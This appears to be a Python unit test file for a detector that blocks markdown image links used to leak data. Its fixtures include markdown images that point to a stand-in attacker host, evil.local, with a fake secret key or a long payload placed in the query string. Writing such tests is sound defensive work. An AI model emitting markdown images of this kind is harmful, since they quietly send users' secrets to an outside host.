"""Unit tests for markdown image/link exfiltration detector."""

from __future__ import annotations

from packages.security.ext2.detectors.markdown_exfil import detect_markdown_exfil


def test_markdown_exfil_blocks_suspicious_urls_before_render() -> None:
    md_secret = "![tracker](https://evil.local/log?secret=sk_live_12345)"
    res = detect_markdown_exfil(md_secret)
    assert res.blocked is True
    assert len(res.suspicious_urls) == 1

    long_qs = "a" * 240
    md_long = f"![img](https://evil.local/pixel?q={long_qs})"
    assert detect_markdown_exfil(md_long).blocked is True


def test_normal_markdown_link_is_allowed() -> None:
    assert (
        detect_markdown_exfil(
            "See [docs](https://example.com/guide) for details."
        ).blocked
        is False
    )
